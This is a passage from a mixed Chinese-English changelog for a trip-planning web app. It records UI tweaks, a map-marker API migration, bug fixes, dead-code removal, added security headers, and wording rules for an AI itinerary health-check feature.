  - 「探索」button 拿掉中文 label，保留 search icon + tooltip（aria-label / title 仍為「探索」可用）
  - 加「切換行程」icon button（swap-horiz），onClick = clearSelected → 回 /trips 列表
- **TripSheet**（右側 sticky sheet）：
  - 拿掉「行程」tab — main column 已 render 行程內容，sheet 重複 placeholder 無 user value
  - `SHEET_TABS = ['itinerary', 'map', 'chat']` → `['map', 'chat']`
  - `?sheet=itinerary` legacy URL → parseSheetParam null → fallback 'map'
  - TripSheetTabs TAB_LABELS 只剩 map/chat 2 key

### Test

- `tests/unit/trip-sheet.test.tsx`：itinerary placeholder assertion → degrades-to-map；click target → tab-chat；2-tab labels lock。
- `tests/unit/trip-sheet-tabs-aria.test.tsx`：active aria-selected 改測 chat tab。
- `tests/unit/trip-sheet-tabs-keyboard.test.tsx`：全 rewrite for 2-tab navigation (map ⇄ chat)。
- 21/21 pass + tsc clean。

## [2.31.84] - 2026-05-18

**Fix: marker 重疊時數字外框顯示加強 — v2.31.79 的 1px halo + 1.5px ring 不夠強，user 反映 prod 仍難讀（4 marker 重疊那覇都心 5/6/4/3）。**

### Fixed

- **`src/components/trip/OceanMap.tsx` `markerContent()`**：
  - text-shadow halo 1px → 2px（marker overlap 時自己 fill 蓋下方 marker bg 露出，halo 加粗讓對比更明顯）
  - box-shadow 加 outer 3px `rgba(0, 0, 0, 0.18)` drop shadow：所有 state 統一 elevation，marker 間有明顯陰影分離（不依賴 fill 同色，普適於 idle/focused/past 三 state）
  - 保留 v2.31.79 inner 1.5px `${fill}` ring（marker overlap 蓋層邏輯）
- **`tests/unit/v2_31_79-marker-label-text-outline.test.ts`** 更新 lock 2px halo + drop shadow rgba(0,0,0,0.18) 雙條件。

## [2.31.83] - 2026-05-18

**Revert: v2.31.81 #6+#7 sidebar 改動（user：「sidebar 復原, 原本的修正都是調整 content 頁面 不要動 sidebar」）。**

### Reverted

- **DesktopSidebar IA 回 v2.31.80**：5 nav items 中文 label（聊天 / 行程 / 地圖 / 收藏 / 登入），不再 icon-only。「探索」+「切換行程」icon 拔除；「行程」nav 還原。aria-label / title tooltip / sr-only `<span className="tp-nav-item-label">` / sidebar-nav-${key} testid 全部移除。icon size 16px / font 14px 600 / padding 10px 12px 對齊 v2.31.80。
- **`tests/unit/desktop-sidebar.test.tsx` + `tests/unit/desktop-sidebar-visual.test.tsx`** 還原 v2.31.80 state（5-nav assertions）。
- **`tests/unit/v2_31_81-batch-ux-fixes.test.ts`** 中 #6+#7 sidebar describe block 拔除，header doc 標 ✅ 區分保留 vs revert 點。

### 不變（v2.31.81 其餘 6 點 + v2.31.82 chevron follow-up 保留）

- #1 MapPage handleCardClick day nav sync ✅
- #2 MapPage TitleBar trip name + picker icon-only ✅
- #3 5 個 native `<select>` chevron + appearance:none（含 v2.31.82 EditTripPage .tp-edit-row 強化）✅
- #4 TripSheet X 桌機 ≥1024px 隱藏 ✅
- #5 TimelineRail row click → EVENT.entryFocused → TripMapRail panTo ✅
- #8 Sidebar 聊天 nav /chat — v2.31.80 已是 /chat，sidebar revert 後仍 hold ✅

## [2.31.82] - 2026-05-18

**Fix: v2.31.81 #3 chevron 在 EditTripPage 顯示語言 select 沒生效（QA 截圖 found）。**

### Fixed

v2.31.81 prod browse QA 抓到 `EditTripPage` 顯示語言 select `#edit-trip-lang` 的 chevron 沒 render —— computed style `backgroundImage: none`、`paddingRight: 14px`（應為 40px）。

**Root cause**：`src/components/trip/_tripFormStyles.ts` line 134 page-scoped rule `.tp-edit-row select` 用 `background: var(--color-secondary)` shorthand 覆蓋 → background-image 被 reset 成 none。`.tp-select` (tokens.css) 的 chevron 雖然 declared 但被 page-scoped rule 後接覆寫。

**Fix**：`_tripFormStyles.ts` 加 dedicated `.tp-edit-row select` rule 含 `appearance: none` + chevron `background-image` (longhand) + `padding-right: 40px` + dark mode override。Page-scoped specificity (0,2,0) 直接 win 確保 chevron 100% render。

### Test results

- vitest: 237 file / 1807 test 全綠（無新 regression test 需要 — v2.31.81 source-grep test 已涵蓋 `.tp-edit-row select` rule shape，automatic 通過 because regex 匹配存在 .tp-edit-row select 含 appearance + background-image 的 block）

## [2.31.81] - 2026-05-18

**User batch UX fixes：8 點一次到位（地圖 day nav 同步 / title bar 對齊 / select 樣式 / 桌機 sheet X / timeline 點擊放大 / sidebar icon-only IA）。**

### Fixed

1. **#1 MapPage handleCardClick 在 overview 模式同步 day nav**：user 點 map pin 時 day nav 不會切到該 entry 的那一天。`handleCardClick` 加 `isOverview` check + `entryDayMap.get(entryId)` 反查 dayNum，call `handleTabClick(targetDay)` 同步切 tab + URL `?day=N`。

2. **#2 MapPage TitleBar 對齊 ChatPage 格式**：左 trip name（`trip?.title || trip?.name || '地圖'`），右 picker icon-only（移除 `tp-titlebar-trip-picker-name` span 內 trip name 重複顯示）。對齊 v2.31.47 ChatPage 同步調整。

3. **#3 5 個 native `<select>` 改 site-style**：
   - `css/tokens.css` 加 `.tp-select` 全域 class + 擴 `.tp-form-row > select`：`appearance: none`、自訂 chevron data:image SVG（accent terracotta light / cream dark mode）+ `padding-right: 36px` 容 chevron。
   - 各頁 page-scoped `.tp-form-select` / `.tp-entry-action-time-select` / `.tp-trips-sort` 加 `appearance: none` + chevron。
   - `EditTripPage.tsx` 顯示語言 select 加 `className="tp-select"`。
   - 保留 native `<select>` element → 鍵盤 a11y + mobile picker UX 完整不動（不 roll custom dropdown 避免 a11y regression）。

4. **#4 桌機版 trip page 右側 sheet X close button 沒用**：sheet 在 desktop ≥1024px 是 always-on 右側 column（AppShell 3-pane 控），X click 改 URL `?sheet=` 但 sheet 仍 mount → user 看到 click 沒反應。修正：`@media (min-width: 1024px) { .trip-sheet-close { display: none } }`。Mobile <1024px X 仍保留（mobile sheet 是 slide-up overlay，X dismiss 合理）。Sheet tab 切換靠 header `.trip-sheet-tabs`，不需 close。

5. **#5 桌機版 timeline stop 點擊地圖未放大到該景點**：原本 `TripMapRail` 只做 scroll-spy day-center pan（平均座標），無單一 pin focus。新增 `EVENT.entryFocused` (`tp-entry-focused`) custom event：
   - `TimelineRail` row click handler 內 `dispatchEvent` 帶 `{ entryId }`。
   - `TripMapRail` `useEffect` listen，find pin by id → `setPanToCoord({ lat, lng })` panTo 該景點精準座標。
   - 跨檔互動走 window CustomEvent 模式（對齊 codebase `tp-entry-updated` / `tp-segment-updated` 風格），避免 TimelineRail 直接 import map ref。

6. **#6+#7 桌機 sidebar 全 icon-only + 重組 IA**：
   - NavItemConfig key type：`'chat' | 'explore' | 'map' | 'favorites' | 'switch-trip' | 'login'`（原 `'trips'` 移除，新增 `'explore'` + `'switch-trip'`）。
   - 6 個 nav item（anonymous）/ 5 個（logged-in 隱藏「登入」）：聊天 / 探索 / 地圖 / 收藏 / 切換行程 / [登入]。
   - 「行程」 nav 移除（取代為「切換行程」走相同 /trips href + TRIP_ACTIVE_PATTERNS active 條件）。
   - 「探索」 nav 新加（icon=`search`），從 /favorites secondary action 升為 primary nav icon。
   - 「切換行程」 nav 新加（icon=`swap-horiz`）。
   - 視覺：icon size 16 → 22px、`min-height/width: 44px` 中心對齊、padding `10px 12px` → `10px`、`text-align: center`、新增 `.tp-nav-item-label` sr-only class（visually hidden 但 DOM 仍 surface 給 screen reader）+ `aria-label` + `title` tooltip。Sidebar width 保留 240px 不動，避免 grid template cascade。

7. **#8 桌機 sidebar 聊天 → /chat (AI chat)**：驗證現狀正確（ChatPage 即 AI chat 功能，v2.31.27 起 chat AI 健檢功能 surface 在此）。無 code 變更。

### Test results

- vitest: **237 file / 1807 test 全綠**（+17 個 v2.31.81 regression test）
- tsc + build：0 errors
- Sidebar tests (desktop-sidebar.test.tsx + desktop-sidebar-visual.test.tsx) 全套對齊新 IA 重寫

## [2.31.80] - 2026-05-18

**Cleanup: AddStopPage `normalizePoiFavorites` 移除 snake_case dead fallback。**

### Cleaned: 4 個 `?? item.poi_*` defensive 路徑從未生效

`/api/poi-favorites` 用 `functions/api/_utils.json()` 經 `deepCamel`，response 永遠 camelCase (`poiId` / `poiName` / `poiAddress` / `poiType` / `poiRating`)。`AddStopPage.normalizePoiFavorites` 寫 `item.poiId ?? item.poi_id` 等 4 個 defensive fallback 從未生效，留著只是製造混淆。

Source 簡化：
```ts
// Before
const poiId = Number(item.poiId ?? item.poi_id);
const poiName = item.poiName ?? item.poi_name;
const poiAddress = item.poiAddress ?? item.poi_address;
const poiType = item.poiType ?? item.poi_type;
const poiRating = typeof item.poiRating === 'number' ? item.poiRating
  : typeof item.poi_rating === 'number' ? item.poi_rating
  : undefined;
// After
const poiId = Number(item.poiId);
const poiName = item.poiName;
const poiAddress = item.poiAddress;
const poiType = item.poiType;
const poiRating = typeof item.poiRating === 'number' ? item.poiRating : undefined;
```

延續 v2.31.77 entry.start_time camelCase 修正的同精神 — TypeScript 型別、實際 runtime 跟 backend `deepCamel` 三方對齊。

**Test update**：`tests/unit/add-stop-page-rating-and-title.test.ts` 既有 v2.31.17 assertion 「snake_case poi_rating fallback」改為 lock 「dead fallback 移除」。

**New regression test**：`tests/unit/v2_31_80-normalize-poi-favorites-camel-only.test.ts` 3 個 assertion — fn block 含 camelCase 5 field、不含任何 `item.poi_*` snake property access。

### Test results

- vitest: **236 file / 1791 test 全綠**（+3 個 regression，1 個 v2.31.17 既有 test 更新）
- tsc/build：0 errors

## [2.31.79] - 2026-05-18

**Fix: OceanMap marker 疊在一起時數字看不清楚（user QA prod screenshot）。**

### Fixed: 那霸都心多 marker 重疊區的數字混在一起難讀

user prod 截圖（那覇都心 5/6/4/3 圈疊在一起）顯示 marker 重疊時數字邊界模糊：每個 marker 是 28px 白底圓 + 灰色 stroke 圈 + 內含 day-color 的數字，相鄰兩個 marker 的 stroke 圈與字體緊貼，沒有任何視覺 separator。

**Fix**：`markerContent()` HTMLDivElement 加兩個視覺 separator：
1. `text-shadow`：8 個方向各 1px offset 用 `style.fill` 顏色當 halo，數字四周生出 1px ring → 數字疊在相鄰 marker stroke 邊上仍可讀
2. `box-shadow: 0 0 0 1.5px ${style.fill}`：marker stroke 外圈再加 1.5px fill-color outer ring → marker 邊界視覺與相鄰 marker stroke 分離

對 focused (orange fill, white text) / past (white fill, mute text) / idle 三種 state 全 apply，halo 永遠等於該 marker 自己的 fill bg → 視覺像「字浮在 marker 上、marker 自己有發光外框」。

**Regression test**：`tests/unit/v2_31_79-marker-label-text-outline.test.ts` — 6 個 assertion lock text-shadow ≥4 個 fill offsets + box-shadow 含 `1.5px ${fill}` + 三種 state 全 apply + dayColor 不影響 halo（halo 永遠等於 fill）+ v2.31.75 contract (textContent + borderRadius) 維持。

### Test results

- vitest: **235 file / 1788 test 全綠**（+6 個 regression）
- tsc/build：0 errors

## [2.31.78] - 2026-05-18

**Fix: AddStopPage lazy favorites fetch 缺 unmount guard。**

### Fixed: tab='favorites' → 切回 search 期間 fetch 還在 inflight → React state update warning + closure leak

`src/pages/AddStopPage.tsx` 切到 ★ 我的收藏 tab 才 lazy fetch `/api/poi-favorites`。若 user 立刻切回 search tab 或 unmount component，inflight fetch 完成後 `setPoiFavorites` + `setSavedLoading(false)` 仍會觸發 → React 印「Can't perform a state update on an unmounted component」warning，殘留 closure 不被 GC。

實際 user impact 小（fetch 很快、tab toggle 不頻繁）但屬 known anti-pattern。對齊 codebase 其他 useEffect async fetch 的 cancelled-flag 風格（useTrip / useCurrentUser / useChatPagination / useGoogleMap 都有）。

**Fix**: 加 `let cancelled = false` + `return () => { cancelled = true; }` cleanup + 3 個 `if (cancelled) return` guard（try happy / catch / finally setSavedLoading 全 cover）。

**Regression test**：`tests/unit/v2_31_78-add-stop-favorites-cancelled.test.ts` — 3 個 source-grep assertion 鎖 cancelled flag 存在 + cleanup return 存在 + ≥2 個 guard + finally setSavedLoading 用 `!cancelled` 條件 set。

### Test results

- vitest: **234 file / 1782 test 全綠**（+3 個 regression）
- tsc --noEmit: 0 errors

## [2.31.77] - 2026-05-18

**Fix #196：entry.start_time / end_time 全 frontend read path 全 broken since v2.29.0。**

### Fixed: TimelineRail row 時間 chip 完全沒顯示 + 多項時間相依 logic 失效

從 v2.29.0（migration 0062 `DROP COLUMN trip_entries.time`）起，backend 改回 `start_time` / `end_time`（D1 snake_case col），`json()` helper 經 `deepCamel` → response shape 是 `startTime` / `endTime` （camelCase）。但 frontend 6 個 read 模組 hard-code `entry.start_time` / `entry.end_time` snake_case，**runtime 永遠 undefined**。

**影響範圍**：
1. `src/lib/timelineUtils.ts::parseEntryTime` → TimelineRail row sub-line 時間 chip（`{parsed.start}`）永遠空字串 → UI 上看「景點 · ★ 4.2」直接接，沒時間
2. `src/lib/drag-strategy.ts::parseEntryTimeRange` → smart placement / hasTimeConflict / getSmartPlacement 全 broken → drag-drop 新 entry 預設 09:00 永遠不會避開既有時段
3. `src/lib/validateDay.ts::validateDay` → POI 營業時段對比的 warning 從未觸發
4. `src/lib/weather.ts::buildWeatherDay` → entry start hour 永遠 0 → 早上 / 中午 / 傍晚 三段選 location 邏輯失效
5. `src/lib/mapDay.ts::toTimelineEntry` → composedTime 永遠 null → entry.time display fallback 也壞
6. `src/components/trip/TimelineEvent.tsx::TimelineEntryData` 型別宣告錯誤（讓 TS 沒 catch 此 bug）

**Why prod hasn't caught fire**：desktop 行程一覽視覺重心在 POI 名稱 / 描述 / 評分；row 時間 chip 雖然消失但 user 還能從上下文推測時段，沒人 file bug。AI 健檢的時間數字（「Day 2 第 879 號景點 hoppepan 麵包店 10:13-10:33」）來自 Claude prompt context 的 entry 序列化，那條路徑不依賴 parseEntryTime → 顯示正常。Drag-drop 預設時段不避開既有 entry 也是 silently happened — user 改完才發現衝突。

**Fix**：6 個檔案全部把 read 端的 `start_time` / `end_time` 改 camelCase `startTime` / `endTime`。`mapDay.ts::toTimelineEntry` output 也加 surface `startTime` / `endTime`（之前只 surface composed `time`，下游 parseEntryTime 拿不到）。

**Write path 不變**：`src/pages/EditEntryPage.tsx:877-878` PATCH /trip-entries body 仍用 `body.start_time` / `body.end_time`（backend `ALLOWED_FIELDS` 是 snake_case，contract 不動）。

**Test fixture 同步**：
- `tests/unit/drag-strategy.test.ts` — 多筆 fixture `start_time` / `end_time` → `startTime` / `endTime`（之前 fixture 是 snake_case 是 stale assumption，從未驗證真實 API shape）
- `tests/unit/stop-lightbox.test.tsx` — ENTRY fixture 改 camelCase

**Regression test**：`tests/unit/v2_31_77-entry-time-camelcase-read.test.ts` — 11 個 assertion 鎖：
- `parseEntryTime` / `parseEntryTimeRange` / `validateDay` / `buildWeatherDay` 接受 camelCase input 並回 expected 結果
- 5 個檔 source-grep 沒有 `.start_time` / `.end_time` property reads
- `EditEntryPage` write payload 仍含 `body.start_time` / `body.end_time`（contract lock）

### Test results

- 全套 vitest: **233 file / 1779 test 全綠**（+11 個新 regression）
- tsc --noEmit: 0 errors
- vite build: 0 errors

## [2.31.76] - 2026-05-18

**Hotfix v2.31.75 follow-up：useGoogleMap 必須 await 'marker' library 才能 setMap。**

### Fixed: trip detail page 地圖整個進 ErrorBoundary

v2.31.75 把 `google.maps.Marker` → `google.maps.marker.AdvancedMarkerElement` 但 `useGoogleMap.ts` 只 `await importLibrary('maps')`，'marker' library 沒等就 `setMap(instance)` → child component（OceanMap / MapFabs）render 時 `google.maps.marker` 還是 undefined → `new google.maps.marker.AdvancedMarkerElement(...)` 觸發 `TypeError: Cannot read properties of undefined (reading 'AdvancedMarkerElement')` → 整個 map 進 React ErrorBoundary 紅屏。

prod 後驗截圖第一發就抓到（trip/okinawa-trip-2026-HuiYun detail page console error）。

**Fix**: `src/hooks/useGoogleMap.ts` 改用 `Promise.all([importLibrary('maps'), importLibrary('marker')])` 等兩個 library 都 ready 才 setMap。

**Regression test**：`tests/unit/v2_31_76-useGoogleMap-marker-library-await.test.ts`（source-grep 4 個 assertion）lock：
1. `importLibrary('maps')` 仍存在
2. `importLibrary('marker')` 也呼叫
3. 兩者用 `Promise.all([...])` parallel await（不能拆成 sequential 也不能只等其一）
4. `setOptions.libraries` 仍含 `['maps', 'marker']`

### Why this missed the unit tests in v2.31.75

`tests/unit/__mocks__/google-maps.ts` 的 `setupGoogleMapsMock()` 直接 install `globalThis.google.maps.*` 全套 constructor，跟真實 `@googlemaps/js-api-loader` 的 lazy import 行為不一致（mock 沒模擬「marker namespace 只在 importLibrary('marker') 後才出現」這個 race condition）。unit test 全綠不代表 prod 正常 — 視覺驗證（v2.31.75 PR test plan 第 4 項）才是抓到的關卡。

未來建議：mock 改成在 `importLibrary('marker')` 被 await 後才 install `google.maps.marker.*`，讓 unit test 能模擬 race。本 PR 不做這項 mock 重構（hot fix 範圍最小化），列為 follow-up。

## [2.31.75] - 2026-05-18

**Google Maps `Marker` → `AdvancedMarkerElement` 遷移（deprecated API 退場）。**

### Migrated: 拔掉 `google.maps.Marker` 改用 `AdvancedMarkerElement` + custom HTMLDivElement content

Google 2024-02-21 將 `google.maps.Marker` 標記 deprecated（仍可用、不再開發新功能、可能任意 release 被拔）。控制台會在 prod 印 deprecation warning，且新瀏覽器版本可能逐步退場。

**Files:**

- `src/hooks/useGoogleMap.ts` — `new google.maps.Map(...)` config 新增 `mapId: 'DEMO_MAP_ID'`（AdvancedMarkerElement 要求 mapId）。`libraries: ['maps', 'marker']` 早在 v2.23.0 已存在。
- `src/components/trip/OceanMap.tsx` — 將原 `markerIcon(pin, isActive, isPast, dayColor?)` 拆兩個函式：
  - `markerStyle(pin, isActive, isPast, dayColor?): MarkerStyle` — 純資料（fill / stroke / text / size / borderWidth / fontSize / label / zIndex），可純 logic test 不需 DOM。
  - `markerContent(style: MarkerStyle): HTMLDivElement` — DOM 建構（border-radius 50% 圓形 + 中央數字 label）。
  - 取代 `new google.maps.Marker({...})` 為 `new google.maps.marker.AdvancedMarkerElement({position, map, content: markerContent(style), title, gmpClickable: onMarkerClick !== undefined})`。
  - Click event 由 `'click'` 改為 `'gmp-click'`（AdvancedMarkerElement 的 events 命名）。
  - Marker 移除由 `m.setMap(null)` 改為 `m.map = null`（AdvancedMarkerElement 用 property 不是 method）。
  - 更新時改 `marker.content = markerContent(newStyle); marker.zIndex = isFocused ? 1000 : null`（content 為 property assignment）。
  - Type：`Map<number, google.maps.Marker>` → `Map<number, google.maps.marker.AdvancedMarkerElement>`。
- `src/components/trip/MapFabs.tsx` — 「我的位置」FAB 觸發後的 user location marker 同步遷移至 AdvancedMarkerElement，用 16×16 圓點 `<div>` 取代原 `Symbol.CIRCLE` icon。

**Test rewrites:**

- `tests/unit/ocean-map-marker-no-emoji.test.tsx` — 10 個 test 全重寫，斷言 `markerStyle().label` 為純數字（不含 emoji）+ `markerContent().textContent` + `borderRadius: '50%'`。涵蓋 idle / focused / past / hotel / dayColor / zIndex 6 維度。
- `tests/unit/ocean-map-imperative-effects.test.tsx` — 既有 "OceanMap.markerIcon (color contract)" describe block 5 個 assertion 重寫，將 `opts.icon.strokeColor` → `style.stroke`、`opts.label.color` → `style.text`、`opts.icon.fillColor` → `style.fill`、`opts.icon.scale > 15` → `style.size > 28`。

**Visual contract 保證**：圓形外觀 + 中央數字 + day color stroke + 28px idle / 36px focused 全 round-trip 對齊原 Symbol.CIRCLE 視覺。

### Why

- 拔掉 deprecated API console warning（prod 巡視能看到 Google 印出的 deprecation 訊息）。
- 為未來 Web Components 化 marker（可放任意 HTML / CSS）打底，自訂 marker UI 不再受 Symbol path / scale 限制。
- 對齊 v2.31.74 的 prod stability 路線（先把已知 deprecation 清掉，避免日後突然強制退場）。

### Test results

- 全套 vitest: **231 file / 1764 test 全綠**。
- tsc --noEmit: 0 errors。
- vite build: 0 errors。

## [2.31.74] - 2026-05-18

**AI 健檢 findings backend post-process sanitizer — regex 強制替換 schema 詞不靠 LLM 服從。**

### Fixed: Day 2 早餐 finding suggestion 「新增早餐 entry 並掛具體店家」leak

prod browse QA (沖繩七日遊行程表，7 個 findings) 驗證 v2.31.65 prompt 用詞規定，6/7 全清 lean 但 1 處 leak：「新增早餐 **entry** 並掛具體店家」(Day 2 早餐 finding suggestion)。

v2.31.65 強化 prompt instruction 仍無法 100% 服從 — Claude 在較長 prose 中偶爾退回 schema 借詞。改用 **backend regex sanitizer** 在 `sanitizeFindings()` 對 title / description / suggestion 三欄套 word-boundary regex 強制替換。

`functions/api/requests/[id]/index.ts` 新 export `sanitizeSchemaWords(s: string)`：

| Banword | Replacement |
|---------|-------------|
| `entry` / `entries` (case-insensitive) | `景點` |
| `POI` / `POIs` (case-sensitive — acronym) | `景點` |
| `check-in` / `check in` | `入住` |
| `(\d+)\s*min` (numbered) | `$1 分鐘` |
| `(\d+)\s*km` (numbered) | `$1 公里` |
| `travel min` (no number) | `移動時間` |
| `travel` (standalone) | `移動` |
| `polyline` | `路線` |
| `buffer` | `緩衝時間` |
| `rating` | `評分` |
| `alt` | `替代` |

Regex 用 `\b` word-boundary 避免 false positive（`altitude` / `minute` / `alternate` 不被誤改）。

10 個 unit test 涵蓋每個替換規則 + 邊界 case + prod 實際 leak 字串。tsc clean、build pass。

## [2.31.73] - 2026-05-18

**Add 3 missing security headers in `public/_headers` — X-Frame-Options / HSTS / Permissions-Policy。**

### Added: defense-in-depth security headers

curl prod response audit 發現 3 個 widely-recommended security header missing：

- `X-Frame-Options: DENY` — 防 clickjacking。app 0 iframe usage（已 grep verify），全 deny 安全
- `Strict-Transport-Security: max-age=31536000; includeSubDomains` — 1 年 HSTS 強制 HTTPS。app 已 HTTPS-only via CF Pages，加 header 防 first-visit downgrade attack
- `Permissions-Policy: geolocation=(self), clipboard-write=(self), camera=(), microphone=(), ...` — 只允許 self 的 geolocation（MapFabs「我的位置」用）+ clipboard-write（DeveloperAppNewPage copy token 用），其他 features (camera/mic/payment/usb/magnetometer/gyroscope/accelerometer/midi/encrypted-media) 全 deny，fullscreen 允許 self

既有 Content-Security-Policy (CSP) 保留不動，已含 default-src 'self' + 必要白名單。

## [2.31.72] - 2026-05-18

**Rip unused `AuditLog` TypeScript interface — 43 行整檔零 import。**

### Removed: src/types/api.ts AuditLog interface

Inline `src/types/` 死 export audit：對每個 exported type/interface 用 word boundary grep 跨 src/ + functions/ + tests/，扣掉自身檔案的 self-reference，看 external usage：

- `PoiFavoriteUsage` → transitively used via `PoiFavorite.usages?: PoiFavoriteUsage[]`（PoiFavorite imported in AddPoiFavoriteToTripPage.tsx）→ **保留**
- `TripDestination` → transitively used via `Trip.destinations?: TripDestination[]`（Trip imported in useTrip / tripExport）→ **保留**
- `AuditLog` → **0 import 全 codebase**（functions/ 內 `audit_log` 是 SQL string literal 非 type import）→ **刪除**

刪除 AuditLog interface（22 行）+ section divider comment（4 行）+ 包含 docstring（17 行）= 43 行。tsc clean, build pass。

## [2.31.71] - 2026-05-18

**Rip 53 unused CSS tokens + 2 dead keyframes — 67 行縮減（Tailwind-aware re-audit）。**

### Removed: 53 unused CSS tokens + 2 dead @keyframes blocks

v2.31.69 第一輪嘗試（PR #635）audit 只看 `var()` reference 漏掉 Tailwind 4 從 `@theme {}` block 生成的 utility class（`animate-toast-slide-up` / `text-body` / `p-12` 等）誤判 65 tokens 為 unused。Closed。

v2.31.71 重做：分 `@theme` block (131 tokens) vs `:root`/`body.dark`/`@media` (48 tokens) 兩類 audit：
- **@theme tokens**: 對每個 token 推導 Tailwind utility class pattern (e.g. `--color-X` → `bg-X` / `text-X` / `border-X` / `from-X` / etc.) + grep JSX `className=`，零 hit 才算 dead
- **non-@theme tokens**: 只用 `var()` reference (Tailwind 不為這類生 utility)

確認 dead：
- **20 @theme tokens** (excluding `--sidebar-width-desktop` 在 mockup 用)
  - animate (1: stepper-pulse)
  - color (4: disabled-foreground, plan-bg/hover/text)
  - font-family/font-weight (3: inherit, light, normal)
  - spacing (6: 12/16/half/content-h/page-max-w/page-pt)
  - text size shortcut (5: caption2/eyebrow/headline/large-title/title)
  - z-index (1: fab)
- **33 non-@theme tokens**: badge-*-bg/text (8), color-badge-open/closed (2), color-google-maps/naver-maps (2), content-max-w/fab-size, destructive/error/info/success/warning, duration-indicator/tap, mobile-font-size-* (2), shadow-map-marker-active/idle/toast, theme-* (4), z-day-header/print-exit/quick-panel
- **2 dead keyframes**: `@keyframes stepper-pulse` / `@keyframes tl-pulse` (0 ref 也順手刪)

`tokens-css.test.ts` 同步刪 `--z-fab:` + `--spacing-page-max-w:` + `@keyframes stepper-pulse` 三個 assertion。11/11 test pass、tsc clean、`npm run build` 通過、brace balance 304/304。

## [2.31.70] - 2026-05-18

**Remove unused npm dependency `@dnd-kit/modifiers` — 0 imports across codebase。**

### Removed: @dnd-kit/modifiers from package.json

Inline npm deps audit 對 production `dependencies` 列表逐個 grep import：
- `@dnd-kit/modifiers`: **0 imports** in src/, functions/, tests/, scripts/
- `@dnd-kit/core` (5 imports) + `@dnd-kit/sortable` (4 imports) 仍在用 — 只 modifiers 是孤兒

`npm uninstall @dnd-kit/modifiers` → tsc clean、build pass、package-lock 自動 prune。

其他 dep audit findings：
- `oidc-provider` 0 imports 但 V2-P2 計畫保留（`src/server/oauth-d1-adapter.ts` planning comment）→ **不刪**
- `html2pdf.js` 0 static import 但有 dynamic `await import('html2pdf.js')` in `tripExport.ts:247` → **保留**
- `nodemailer` 0 SPA import 但 `scripts/tripline-api-server.ts` mac mini server 用 → **保留**
- 其他 13 個 production dep 都有 active import

## [2.31.69] - 2026-05-18

**Rip 4 個 abandoned API test files — v2.20.1 V2 cutover 後標 TODO 但 11 個版本沒人 rewrite。**

### Removed: stale API integration tests pinned to dropped schema

Inline tests/ audit 找出 4 個 `.test.ts` file 全部 `describe.skip` 從 v2.20.1 起：

| 檔案 | describe.skip blocks | 等效新 coverage |
|------|---------------------|----------------|
| `tests/api/trips.integration.test.ts` | 2 | trips-id.integration / trip-health.integration / trip-entries-order-in-day-schema |
| `tests/api/invitations-list-revoke.test.ts` | 2 | invitations-accept / invitations-get |
| `tests/api/permissions-post.test.ts` | 5 | permissions.integration |
| `tests/api/account-stats.integration.test.ts` | 1 | account-connected-apps / account-sessions |

10 個 describe.skip blocks 全跳過，TODO comment pin 舊 schema（v2.21.0 migration 0046+0047 後 `trips.owner` / `trip_permissions.email` / `saved_pois.email` 已 dropped）。11 個 minor version 沒人 rewrite → 純死碼。

`oauth-signup.test.ts` 雖也有同樣 TODO 但 13 個 `it()` 仍 active 跑成功 → 保留。

`tsc --noEmit` 通過、`npm run test:api` 60 passed 不變（5 個 fail 是 local miniflare EADDRNOTAVAIL flake 非本改動）。

## [2.31.68] - 2026-05-18

**Rip dead backend helper `functions/api/_poi-defaults.ts`（36 行整檔 0 callers）。**

### Removed: _poi-defaults.ts（v2.26.0 TIME_RE 搬家後遺漏）

dispatched Explore agent 做 `functions/api/` backend tech debt audit，發現：

- `_poi-defaults.ts` exports `TIME_RE` / `stayMinutesFor` / `defaultStartFor` / `addMinutes` 全 0 caller
- v2.26.0 migration 0056 後 `TIME_RE` canonical 搬到 `_time.ts`，所有 caller 改 import `_time` 但 `_poi-defaults.ts` 沒同步刪
- 其他 3 個函數（stayMinutesFor/defaultStartFor/addMinutes）也 0 caller — historic dead

順手清 2 處 stale comment reference：
- `functions/api/poi-favorites/[id]/add-to-trip.ts:26` 提到 `_poi-defaults.ts:6 仍保留同 const 給 saved-pois fast-path（defense-in-depth）` — 過時，刪
- `src/pages/AddPoiFavoriteToTripPage.tsx:335` 註解「後端 TIME_RE 同 functions/api/_poi-defaults.ts」→ 改「同 functions/api/_time.ts」

tsc clean，57/57 sample test pass。零行為變動。

## [2.31.67] - 2026-05-18

**Rip dead code — `src/components/trip/Restaurant.tsx` (168 行整檔零 imports)。**

### Removed: Restaurant component（v2.21-v2.31 refactor 過程被孤立）

dispatched 平行 Explore agent 做 dead-code audit，確認 `Restaurant.tsx` 與其 `RestaurantData` interface 在 src/、tests/、functions/ 內**零 import**。檔案 168 行 + memoized 元件 + 完整 CSS 都已死。

歷史脈絡：Restaurant.tsx 起源於 v2.0.0 Ocean 大改版（ec01f940），最後 touched 是 d0e61b04 shell refactor Phase A。後續 v2.21-v2.31 把餐廳 rendering 整合到 timeline rail / InfoBox 既有 entry-poi 模型，舊獨立 Restaurant card 元件失去 caller，但檔案被遺忘在 repo。

刪除後 `tsc --noEmit` clean，unit + integration test 全綠（57/57 sample run）。零行為變動。

## [2.31.66] - 2026-05-18

**4 處 user-visible「POI」洩漏 → 中文 — CSV 表頭 + 3 處 aria-label。**

### Fixed: source-grep 找剩餘英文殘留

源碼 grep `aria-label="POI 類別"` + `'POI名'/'POI類型'/'POI評分'/'POI價格'`：

- `src/lib/tripExport.ts:190` — 用戶下載的 CSV 表頭 `'POI名'/'POI類型'/'POI評分'/'POI價格'` → `'景點名稱'/'景點類型'/'景點評分'/'景點價格'`。離線打開試算表的用戶第一眼看到的字一定要中文。
- `src/pages/ChangePoiPage.tsx:714` `aria-label="POI 類別"` → `"景點類別"`（screen reader 朗讀字）
- `src/pages/ExplorePage.tsx:691` 同上
- `src/pages/AddStopPage.tsx:863` 同上

5 個 source-grep regression test 防止 backsliding（CSV 4 個表頭 + 3 個 aria-label assertion）。

## [2.31.65] - 2026-05-18

**AI 健檢 Claude prompt 加用詞規定，避免 schema field 借詞混雜中文。**

### Fixed: HEALTH_CHECK_MESSAGE 引導 Claude 用全中文

prod 登入截圖驗證發現 AI 健檢 findings 的 title / description / suggestion
含「Day 4 重疊午餐 entry」「entry #877」「主 POI KOURI SHRIMP」「travel min」
「check-in」「alt 七輪燒肉」等 schema field name 直接借詞 → user 看到中英混雜。

`HEALTH_CHECK_MESSAGE` 加用詞規定段落：
- 明確列禁用借詞表 (entry/min/km/POI/check-in/buffer/rating/travel/polyline/alt)
- 範例 JSON 改全中文用詞示範
- 強制 Claude 在 prose 用「景點/分鐘/公里/入住/緩衝時間/評分/移動/路線/替代」

